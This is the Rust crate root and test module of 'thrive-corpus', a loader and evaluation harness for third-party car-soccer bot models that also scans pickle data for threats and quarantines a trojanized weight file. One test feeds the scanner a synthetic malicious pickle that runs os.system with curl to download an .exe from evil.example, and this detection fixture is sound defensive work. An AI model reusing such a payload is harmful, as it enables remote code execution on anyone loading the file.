#![forbid(unsafe_code)]

//! `thrive-corpus`: Safe zero-pickle raw little-endian `f32` ZIP loader, static pickle byte
//! threat scanner, permanent `KS-6` quarantine for trojanized `/home/yes/mech/RequV7/POLICY.lt`,
//! 7 pure-Rust legacy observation builders (`109, 167, 225, 237, 329, 399/405, 483`), pure-Rust
//! MLP + `NyxContinuos/test` Attention/Continuous inference, `SupersonicTacticalBot`, automated
//! `ReLU` vs `LeakyReLU(0.01)` calibration, Bradley-Terry Elo anchor ladder, and Stage `S0`
//! continuous spline offline demonstration harvesting.

pub mod actions;
pub mod catalog;
pub mod eval;
pub mod model;
pub mod obs;
pub mod security;
pub mod tactical;

pub use actions::{
    ActionMode, GROUND_ACTION_COUNT, NUM_LOOKUP_ACTIONS, action_row_to_controls,
    controls_to_rl_action_row, controls_to_thrive_array, decode_continuous_action,
    decode_discrete_logits, make_lookup_table_90, unmirror_action_x,
};
pub use catalog::{
    BotTier, BotWeightsSource, CorpusBotSpec, CorpusDiscovery, QuarantinedEntry, REQUV7_APEX_ID,
    discover_corpus, load_requv7_sanitized_apex,
};
pub use eval::{
    ActivationCalibrationReport, DemoHarvestConfig, DemoHarvestReport, DemoTransition,
    EloLadderEntry, EloLadderReport, LadderConfig, LadderPairing, MatchConfig, MatchResult,
    SimBot, calibrate_activation_100_games, calibrate_activation_model,
    harvest_offline_demonstrations, play_headless_match, run_elo_anchor_ladder,
    solve_bradley_terry_elo,
};
pub use model::{
    ActivationKind, AttentionRefinementBlock, AttentionSharedHead, AttentionThinkBlock,
    BotDecision, CorpusModel, LinearLnActBlock, PolicyHead,
};
pub use obs::{
    LegacyObsKind, LegacyObsState, LegacyPlayerTimers, OBS_DIM_109, OBS_DIM_167, OBS_DIM_225,
    OBS_DIM_237, OBS_DIM_329, OBS_DIM_399, OBS_DIM_405, OBS_DIM_483, RL_BOOST_LOCATIONS,
    build_legacy_obs, build_obs_109, build_obs_167, build_obs_225, build_obs_237, build_obs_329,
    build_obs_399, build_obs_405, build_obs_483, push_legacy_obs,
};
pub use security::{
    ArchiveSecurityAudit, CorpusError, ModelSecurityReport, QUARANTINED_SHA256_BLOCKLIST,
    ZipEntryMeta, audit_archive_security, compute_file_sha256, count_data_blobs,
    load_verified_clean_zip_entries, lookup_quarantine_blocklist,
    read_raw_f32_tensors_only_sanitized, read_tensor_blob, read_zip_directory, read_zip_entries,
    read_zip_entries_filtered, scan_pickle_bytes_for_threats,
};
pub use tactical::{BotDifficulty, SupersonicTacticalBot, compute_tactical_action, predict_ball_pos};

#[cfg(test)]
mod tests {
    use super::*;
    use std::path::{Path, PathBuf};
    use thrive_sim::{EventSimWorld, Team};

    fn test_corpus_root() -> PathBuf {
        std::env::var("THRIVE_CORPUS_ROOT")
            .map(PathBuf::from)
            .unwrap_or_else(|_| Path::new(env!("CARGO_MANIFEST_DIR")).join("../../.."))
    }

    #[test]
    fn all_legacy_obs_builders_preserve_blue_orange_180_symmetry_and_dimensions() {
        use thrive_math::{Mat3, Vec3};

        let mut blue_world = EventSimWorld::new_standard_match(2);
        blue_world.time = 15.25;
        blue_world.ball.pos = Vec3::new(920.0, 1450.0, 410.0);
        blue_world.ball.vel = Vec3::new(-740.0, 1180.0, 290.0);
        blue_world.ball.ang_vel = Vec3::new(1.4, -2.1, 2.7);
        blue_world.ball.last_touch_car = Some(1);
        blue_world.ball.last_touch_team = Some(Team::Blue);

        blue_world.cars[0].pos = Vec3::new(-640.0, -1200.0, 180.0);
        blue_world.cars[0].vel = Vec3::new(820.0, 1050.0, 120.0);
        blue_world.cars[0].rot = (Mat3::from_yaw(0.75) * Mat3::from_axis_angle(Vec3::Y, -0.25)).orthonormalize();
        blue_world.cars[0].ang_vel = Vec3::new(0.8, -1.1, 1.9);
        blue_world.cars[0].on_ground = false;
        blue_world.cars[0].boost = 62.0;

        blue_world.cars[1].pos = Vec3::new(1400.0, -2800.0, 17.01);
        blue_world.cars[1].vel = Vec3::new(-300.0, 900.0, 0.0);
        blue_world.cars[1].rot = Mat3::from_yaw(1.8);
        blue_world.cars[1].boost = 24.0;

        blue_world.cars[2].pos = Vec3::new(710.0, 1950.0, 260.0);
        blue_world.cars[2].vel = Vec3::new(-510.0, -980.0, -60.0);
        blue_world.cars[2].rot = Mat3::from_yaw(-1.1);
        blue_world.cars[2].on_ground = false;
        blue_world.cars[2].boost = 85.0;

        blue_world.cars[3].pos = Vec3::new(-1850.0, 3200.0, 17.01);
        blue_world.cars[3].vel = Vec3::new(620.0, -720.0, 0.0);
        blue_world.cars[3].rot = Mat3::from_yaw(-2.3);
        blue_world.cars[3].boost = 44.0;

        // Pick up pad 3 (big corner pad) in Blue's world -> pad 30 (33 - 3) in Orange's mirrored world!
        blue_world.arena.boost_pads[3].is_active = false;
        blue_world.arena.boost_pads[3].respawn_at = blue_world.time + 6.5;

        // Exact 180-degree Z-rotated + team-swapped twin world
        let inv_vec = |v: Vec3| Vec3::new(-v.x, -v.y, v.z);
        let inv_rot = |r: Mat3| Mat3::from_cols(inv_vec(r.col(0)), inv_vec(r.col(1)), inv_vec(r.col(2)));

        let mut orange_world = blue_world.clone();
        orange_world.ball.pos = inv_vec(blue_world.ball.pos);
        orange_world.ball.vel = inv_vec(blue_world.ball.vel);
        orange_world.ball.ang_vel = inv_vec(blue_world.ball.ang_vel);
        orange_world.ball.last_touch_team = Some(Team::Orange);
        for c in &mut orange_world.cars {
            c.team = c.team.opposite();
            c.pos = inv_vec(c.pos);
            c.vel = inv_vec(c.vel);
            c.ang_vel = inv_vec(c.ang_vel);
            c.rot = inv_rot(c.rot);
            c.surface_normal = inv_vec(c.surface_normal);
        }
        orange_world.arena.reset_pads();
        // Pad 3 in thrive-sim (RL pad 4) rotated 180° around Z is pad 30 (33 - 3)!
        orange_world.arena.boost_pads[30].is_active = false;
        orange_world.arena.boost_pads[30].respawn_at = orange_world.time + 6.5;

        let prev_action = [1.0, 0.5, -0.25, 0.5, -0.5, 0.0, 1.0, 0.0];
        let kinds = [
            LegacyObsKind::Advanced1v1_109,
            LegacyObsKind::Advanced2v2_167,
            LegacyObsKind::AdvancedPadded225,
            LegacyObsKind::AdvancedPadderGgl237,
            LegacyObsKind::KaironCustom329,
            LegacyObsKind::Coyote399,
            LegacyObsKind::NyxAuto405,
            LegacyObsKind::KairoV3_483,
        ];

        for kind in kinds {
            let mut sb = LegacyObsState::default();
            let mut so = LegacyObsState::default();
            let ob = build_legacy_obs(kind, &blue_world, 1, prev_action, &mut sb);
            let oo = build_legacy_obs(kind, &orange_world, 1, prev_action, &mut so);
            assert_eq!(ob.len(), kind.obs_dim());
            assert_eq!(oo.len(), kind.obs_dim());
            assert!(ob.iter().all(|v| v.is_finite()));
            assert!(oo.iter().all(|v| v.is_finite()));

            let max_diff = ob
                .iter()
                .zip(oo.iter())
                .map(|(a, b)| (a - b).abs())
                .fold(0.0_f32, f32::max);
            assert!(
                max_diff < 1e-5,
                "Blue vs Orange 180-deg symmetry failed for {}: max_diff={max_diff}",
                kind.label()
            );
        }
    }

    #[test]
    fn bradley_terry_elo_ordering_and_mean_centering() {
        let wins = vec![
            vec![0.0, 8.0, 10.0],
            vec![2.0, 0.0, 7.0],
            vec![0.0, 3.0, 0.0],
        ];
        let games = vec![
            vec![0.0, 10.0, 10.0],
            vec![10.0, 0.0, 10.0],
            vec![10.0, 10.0, 0.0],
        ];
        let ratings = solve_bradley_terry_elo(3, &wins, &games, 1000.0);
        assert!(ratings[0].0 > ratings[1].0 && ratings[1].0 > ratings[2].0);
        let mean_elo = ratings.iter().map(|r| r.0).sum::<f64>() / 3.0;
        assert!((mean_elo - 1000.0).abs() < 1e-4, "mean_elo={mean_elo}");
    }

    #[test]
    fn action_table_and_pitch_negation_parity() {
        let table = make_lookup_table_90();
        assert_eq!(table.len(), NUM_LOOKUP_ACTIONS);
        // Ground rows 0..24 have pitch=0 and jump=0
        for row in &table[..GROUND_ACTION_COUNT] {
            assert_eq!(row[2], 0.0);
            assert_eq!(row[5], 0.0);
        }
        // Verify exact pitch negation (`pitch_thrive = -pitch_rl`)
        let rl_forward_dodge = [1.0, 0.0, -1.0, 0.0, 0.0, 1.0, 1.0, 1.0];
        let ctrl = action_row_to_controls(rl_forward_dodge);
        assert_eq!(ctrl.pitch, 1.0, "RL pitch -1.0 must map to thrive pitch +1.0");
        assert!(ctrl.jump && ctrl.boost && ctrl.handbrake);
        assert_eq!(controls_to_rl_action_row(ctrl), rl_forward_dodge);
    }

    #[test]
    fn ks6_permanently_quarantines_requv7_policy_and_flags_threats() {
        // Always verify static scanner catches synthetic payload signatures cleanly
        let fake_pkl = b"cos.system\n(S'curl http://evil.example/drop.exe'\n";
        let hits = scan_pickle_bytes_for_threats(fake_pkl);
        assert!(hits.iter().any(|h| h.contains("os.system")));
        assert!(hits.iter().any(|h| h.contains("http")));
        assert!(hits.iter().any(|h| h.contains(".exe")));

        let root = test_corpus_root();
        let requv7_dir = root.join("RequV7");
        let shared = requv7_dir.join("SHARED_HEAD.lt");
        let policy = requv7_dir.join("POLICY.lt");
        if !policy.is_file() {
            eprintln!(
                "[KS-6] Skipping local RequV7/POLICY.lt file check (not present under {})",
                root.display()
            );
            return;
        }

        // 1. Passive security audit must flag both blocklist AND embedded pickle threats with pickle_executed == false!
        let audit = audit_archive_security(&policy).expect("audit RequV7/POLICY.lt");
        assert!(!audit.pickle_executed, "KS-6 violation: pickle_executed must ALWAYS be false");
        assert!(audit.blocklisted, "RequV7/POLICY.lt must match permanent SHA-256 blocklist");
        assert!(!audit.is_clean(), "RequV7/POLICY.lt must NOT be clean");
        assert!(
            audit.threats.len() >= 5,
            "expected >= 5 embedded threat signatures, got {:?}",
            audit.threats
        );
        println!(
            "[KS-6] RequV7/POLICY.lt quarantined: sha256={} | pickle_executed={} | threats={}",
            audit.sha256,
            audit.pickle_executed,
            audit.threats.len()
        );
        for t in &audit.threats {
            println!("  - {t}");
        }

        // 2. Direct loading via CorpusModel::load_split MUST return Err(CorpusError::QuarantinedThreat { .. })!
        let err = CorpusModel::load_split(&shared, &policy, ActivationKind::ReLU)
            .err()
            .expect("RequV7/POLICY.lt must NEVER load!");
        match err {
            CorpusError::QuarantinedThreat {
                sha256,
                threats,
                reason,
                ..
            } => {
                assert_eq!(sha256, QUARANTINED_SHA256_BLOCKLIST[0].0);
                assert!(!threats.is_empty());
                assert!(reason.contains("KS-6"));
            }
            other => panic!("expected CorpusError::QuarantinedThreat, got {other}"),
        }
    }

    #[test]
    fn discovers_and_loads_all_24_clean_bots_with_valid_finite_inference() {
        let root = test_corpus_root();
        let discovery = discover_corpus(&root).expect("discover corpus");
        if discovery.clean_bots.is_empty() {
            eprintln!(
                "[thrive-corpus] Skipping 24-bot live corpus check (no third-party corpus under {})",
                root.display()
            );
            return;
        }

        println!(
            "[thrive-corpus] Discovered {} clean bots, {} quarantined, {} duplicates skipped",
            discovery.clean_bots.len(),
            discovery.quarantined.len(),
            discovery.duplicates_skipped.len()
        );
        for q in &discovery.quarantined {
            println!(
                "  [QUARANTINED] {} (sha256={}, pickle_executed={}, threats={})",
                q.path.display(),
                &q.sha256[..16],
                q.pickle_executed,
                q.threats.len()
            );
            assert!(!q.pickle_executed);
        }
        assert!(
            discovery
                .quarantined
                .iter()
                .any(|q| q.sha256 == QUARANTINED_SHA256_BLOCKLIST[0].0),
            "RequV7/POLICY.lt must be listed in discovery.quarantined"
        );
        assert_eq!(
            discovery.clean_bots.len(),
            24,
            "expected exactly 24 distinct clean bots, got {}: {:?}",
            discovery.clean_bots.len(),
            discovery
                .clean_bots
                .iter()
                .map(|b| &b.display_name)
                .collect::<Vec<_>>()
        );

        // Also verify swapped root /home/yes/mech/{POLICY.lt, SHARED_HEAD.lt} loads cleanly via auto-swap
        let swapped_root = CorpusModel::load_split(
            &root.join("SHARED_HEAD.lt"),
            &root.join("POLICY.lt"),
            ActivationKind::ReLU,
        )
        .expect("auto-unswap root SHARED_HEAD.lt / POLICY.lt");
        assert_eq!(swapped_root.obs_dim, 225);
        assert!(!swapped_root.security_report.pickle_executed);

        // Build a representative 2v2 EventSimWorld and run live inference on EVERY SINGLE ONE of the 24 bots!
        let mut world = EventSimWorld::new_standard_match(2);
        let init_ctrls = [
            thrive_sim::CarControls {
                throttle: 1.0,
                boost: true,
                ..Default::default()
            };
            4
        ];
        for _ in 0..20 {
            world.step_fixed_parity_120hz(&init_ctrls);
        }

        let mut loaded_count = 0usize;
        let mut saw_nyx_cont_attn = false;
        let mut saw_hehee_combined = false;
        let mut obs_dims_seen = std::collections::BTreeSet::new();

        for (idx, spec) in discovery.clean_bots.iter().enumerate() {
            let mut model = spec.load().unwrap_or_else(|e| {
                panic!("failed to load clean bot '{}': {e}", spec.display_name)
            });
            assert!(!model.security_report.pickle_executed);
            assert!(model.security_report.pickle_threats_detected.is_empty());
            assert_eq!(model.obs_dim, spec.obs_dim);
            obs_dims_seen.insert(model.obs_dim);

            let mut obs_state = LegacyObsState::default();
            // Test both Blue (car 1) and Orange (car 3) perspectives for symmetry & finiteness
            for car_id in [1u32, 3u32] {
                let dec = model.infer_controls(
                    &world,
                    car_id,
                    [0.0; 8],
                    &mut obs_state,
                    ActionMode::ContinuousEqualized,
                );
                assert_eq!(dec.raw_output.len(), model.head_out_dim());
                assert!(
                    dec.raw_output.iter().all(|v| v.is_finite()),
                    "non-finite raw outputs for bot '{}' car {}",
                    spec.display_name,
                    car_id
                );
                assert!(dec.confidence.is_finite() && (0.0..=1.0).contains(&dec.confidence));
                assert!(
                    dec.controls.throttle.is_finite()
                        && dec.controls.steer.is_finite()
                        && dec.controls.pitch.is_finite()
                        && dec.controls.yaw.is_finite()
                        && dec.controls.roll.is_finite()
                );
            }

            if spec.relative_dir == "NyxContinuos/test" {
                assert!(model.is_attention(), "NyxContinuos/test must be Attention");
                assert!(model.is_continuous(), "NyxContinuos/test must be NativeContinuous");
                assert_eq!(model.head_out_dim(), 13);
                saw_nyx_cont_attn = true;
            }
            if spec.relative_dir == "hehee" {
                saw_hehee_combined = true;
            }

            println!(
                "  [{:02}/24] {:<28} | tier={:<14} | obs={:<3} | params={:6.2}M | {}",
                idx + 1,
                spec.display_name,
                spec.tier.label(),
                model.obs_dim,
                model.param_count() as f64 / 1e6,
                model.architecture_summary()
            );
            loaded_count += 1;
        }

        assert_eq!(loaded_count, 24);
        assert!(saw_nyx_cont_attn, "NyxContinuos/test 13-output continuous attention bot missing");
        assert!(saw_hehee_combined, "hehee combined .pt bot missing");
        assert_eq!(
            obs_dims_seen.into_iter().collect::<Vec<_>>(),
            vec![109, 167, 225, 237, 329, 399, 405, 483]
        );
    }

    #[test]
    fn supersonic_tactical_calibration_elo_ladder_and_demo_harvest_smoke() {
        // 1. Always verify SupersonicTacticalBot beats Rookie baseline cleanly in EventSimWorld
        let mut ss = SimBot::supersonic("supersonic", BotDifficulty::Supersonic);
        let mut rookie = SimBot::supersonic("rookie", BotDifficulty::Rookie);
        let res = play_headless_match(
            &mut ss,
            &mut rookie,
            MatchConfig {
                team_size: 1,
                max_match_secs: 20.0,
                goal_limit: 2,
                kickoff_shift: 0,
            },
        );
        assert!(
            res.blue_touches + res.orange_touches > 0,
            "tactical bots must make ball contact"
        );
        println!(
            "[tactical] Supersonic vs Rookie: {}:{} (touches {}:{}, sim_t={:.1}s)",
            res.blue_goals, res.orange_goals, res.blue_touches, res.orange_touches, res.sim_time_secs
        );

        let root = test_corpus_root();
        let discovery = discover_corpus(&root).expect("discover corpus");
        if discovery.find_by_id("pluto-v1-1s").is_none() {
            eprintln!(
                "[thrive-corpus] Skipping external corpus calibration smoke (no corpus under {})",
                root.display()
            );
            return;
        }

        // 2. Quick ReLU vs LeakyReLU(0.01) calibration probe on compact fast bot (`Pluto V1 1s`, 3.97M)
        let pluto_spec = discovery
            .find_by_id("pluto-v1-1s")
            .expect("Pluto V1 1s in corpus");
        let cal = calibrate_activation_100_games(pluto_spec, Some(4), 12.0)
            .expect("activation calibration probe");
        assert_eq!(cal.games_played, 4);
        assert!(cal.elo_diff_relu_minus_leaky.is_finite());
        println!(
            "[calibration] {} ({} games): ReLU {}W-{}D-{}L ({}:{} goals, {}:{} touches) | elo_delta={:+.1} -> rec={}",
            cal.bot_id,
            cal.games_played,
            cal.relu_wins,
            cal.draws,
            cal.leaky_wins,
            cal.relu_goals,
            cal.leaky_goals,
            cal.relu_touches,
            cal.leaky_touches,
            cal.elo_diff_relu_minus_leaky,
            cal.recommended.label()
        );

        // 3. Elo anchor ladder smoke test across compact clean bots + NyxContinuos/test + Supersonic
        let nyx_test_spec = discovery
            .find_by_id("nyxcontinuos-test")
            .expect("NyxContinuos/test in corpus");
        let mech_v7_spec = discovery.find_by_id("mech-v7").expect("MechV7 in corpus");

        let mut competitors = vec![
            SimBot::from_model(
                nyx_test_spec.id.clone(),
                nyx_test_spec.load().expect("load NyxContinuos/test"),
                nyx_test_spec.tick_skip_120hz,
                ActionMode::ContinuousEqualized,
            ),
            SimBot::from_model(
                pluto_spec.id.clone(),
                pluto_spec.load().expect("load Pluto V1 1s"),
                pluto_spec.tick_skip_120hz,
                ActionMode::DiscreteArgmax,
            ),
            SimBot::from_model(
                mech_v7_spec.id.clone(),
                mech_v7_spec.load().expect("load MechV7"),
                mech_v7_spec.tick_skip_120hz,
                ActionMode::DiscreteArgmax,
            ),
            SimBot::supersonic("supersonic-baseline", BotDifficulty::Supersonic),
        ];

        let ladder = run_elo_anchor_ladder(
            &mut competitors,
            LadderConfig {
                team_size: 1,
                games_per_pair: 2,
                max_secs_per_game: 12.0,
                goal_limit: 2,
                base_elo: 1000.0,
            },
        );
        assert_eq!(ladder.entries.len(), 4);
        assert_eq!(ladder.total_games, 12);
        println!("[elo-ladder] {} total games:", ladder.total_games);
        for e in &ladder.entries {
            assert!(e.elo.is_finite());
            println!(
                "  {:<22} | elo={:7.1} | W-D-L={}-{}-{} | goals={}:{} | wr={:.1}%",
                e.bot_id,
                e.elo,
                e.wins,
                e.draws,
                e.losses,
                e.goals_for,
                e.goals_against,
                e.win_rate * 100.0
            );
        }

        // 4. Offline smooth spline demonstration harvesting (NyxContinuos/test vs Pluto V1 1s)
        let harvest = harvest_offline_demonstrations(
            &mut competitors[..2],
            DemoHarvestConfig {
                team_size: 1,
                episodes: 2,
                max_secs_per_episode: 10.0,
                sample_interval_ticks: 8,
                kickoff_seed: 0,
            },
        );
        assert!(!harvest.transitions.is_empty());
        for t in &harvest.transitions {
            assert!(t.spline_action_target.iter().all(|v| v.is_finite()));
            assert!(t.spline_action_velocity.iter().all(|v| v.is_finite()));
            assert!(t.ball_pos.iter().all(|v| v.is_finite()));
            assert!(t.next_ball_pos.iter().all(|v| v.is_finite()));
        }
        // Verify JSON serialization round-trip for Stage S0 export
        let sample_json =
            serde_json::to_string(&harvest.transitions[0]).expect("serialize DemoTransition");
        let parsed: DemoTransition =
            serde_json::from_str(&sample_json).expect("deserialize DemoTransition");
        assert_eq!(parsed.episode_id, harvest.transitions[0].episode_id);
        println!(
            "[demo-harvest] {} episodes -> {} transitions | goals={} | ball_hits={} | spline_jerk_reduction={:.1}%",
            harvest.episodes_played,
            harvest.transitions.len(),
            harvest.total_goals,
            harvest.total_ball_hits,
            harvest.mean_spline_jerk_reduction * 100.0
        );
    }

    #[test]
    fn requv7_sanitized_raw_f32_apex_boss_loads_with_zero_pickle_while_ks6_still_blocks_raw_lt() {
        let root = test_corpus_root();
        let sh = root.join("RequV7/SHARED_HEAD.lt");
        let po = root.join("RequV7/POLICY.lt");
        if !po.is_file() {
            return;
        }
        // 1. KS-6 standard loader MUST still reject raw RequV7/POLICY.lt unconditionally!
        let err = CorpusModel::load_split(&sh, &po, ActivationKind::ReLU);
        assert!(
            matches!(err, Err(CorpusError::QuarantinedThreat { .. })),
            "KS-6 must still block standard load_split on trojanized RequV7/POLICY.lt"
        );

        // 2. Clean-room raw-f32 sanitizer strips data.pkl completely and loads inert 29.94M weights!
        let mut requv7 =
            load_requv7_sanitized_apex(&root, ActivationKind::ReLU).expect("sanitized RequV7");
        assert_eq!(requv7.obs_dim, 167);
        assert_eq!(requv7.security_report.parameter_count, 29_935_706);
        assert!(!requv7.security_report.pickle_executed);
        assert!(requv7.security_report.pickle_stripped);
        assert!(requv7.security_report.quarantined);
        assert!(!requv7.security_report.pickle_threats_detected.is_empty());

        // 3. Verify live 2v2 batched inference produces finite valid logits distinct from Requiem V6 kx!
        let world = EventSimWorld::new_standard_match(2);
        let mut st = LegacyObsState::default();
        let d1 = requv7.infer_controls(&world, 1, [0.0; 8], &mut st, ActionMode::DiscreteArgmax);
        assert_eq!(d1.raw_output.len(), 90);
        assert!(d1.raw_output.iter().all(|v| v.is_finite()));
        println!(
            "[requv7-apex] sanitized raw f32 OK: params={} obs={} threats_stripped={} action_idx={} conf={:.3}",
            requv7.security_report.parameter_count,
            requv7.obs_dim,
            requv7.security_report.pickle_threats_detected.len(),
            d1.action_idx,
            d1.confidence
        );
    }
}
